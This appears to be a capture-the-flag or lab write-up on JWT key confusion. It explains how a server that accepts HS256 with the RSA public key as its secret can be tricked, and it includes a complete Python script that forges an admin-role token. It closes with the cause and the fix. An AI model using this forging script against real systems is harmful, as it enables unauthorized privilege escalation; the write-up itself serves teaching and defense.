# Challenge 2 — Key Confusion (RS256 to HS256)

## The idea

RS256 (asymmetric) and HS256 (symmetric) both use a "key" to check the stamp,
but they are different kinds of keys. RS256 has a public key that anyone can
see. HS256 has one shared secret. If the server accepts HS256 tokens but uses
the RSA *public* key as the HS256 secret, an attacker can sign HS256 tokens
with the public key — because the public key is public.

## Steps

1. Log in and copy the token. The header says RS256 and the `kid` is
   `corp-rsa-1`.
2. Get the RSA public key (the PEM file).
3. Forge a new token: header `alg` HS256, keep `kid` as `corp-rsa-1`,
   payload `role` set to `admin`.
4. Sign it with HS256 using the public key bytes as the secret.
5. Use the token. The server checks it with the same public key bytes and
   the stamp matches.

## One trap

jwt.io does not work for this step: it trims the secret you paste, dropping
the trailing newline of the PEM file. HMAC is byte-exact, so the signature
comes out wrong. Sign with a Python script instead, reading the PEM file as
raw bytes (`"rb"`).

```python
import base64, hashlib, hmac, json, time

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

# The RSA public key bytes ARE the HS256 secret here.
# Read as raw bytes ("rb") so the trailing newline is kept.
secret = open("public.pem", "rb").read()

header = {"alg": "HS256", "typ": "JWT", "kid": "corp-rsa-1"}
now = int(time.time())
payload = {
    "sub": "j.miller",
    "name": "Jordan Miller",
    "role": "admin",
    "dept": "Engineering",
    "challenge": 2,
    "iat": now,
    "exp": now + 900
}

signing_input = (
    b64url(json.dumps(header, separators=(",", ":")).encode())
    + "."
    + b64url(json.dumps(payload, separators=(",", ":")).encode())
)
signature = hmac.new(secret, signing_input.encode(), hashlib.sha256).digest()
token = signing_input + "." + b64url(signature)
print(token)
```

## Why it works

The server confused two kinds of keys: it used a public key where a secret
belonged. Anything public can never be a secret.

## The fix

Never use an RSA public key as an HMAC secret. Keep RS256 keys and HS256
secrets separate, and only accept the algorithm the server itself chose.
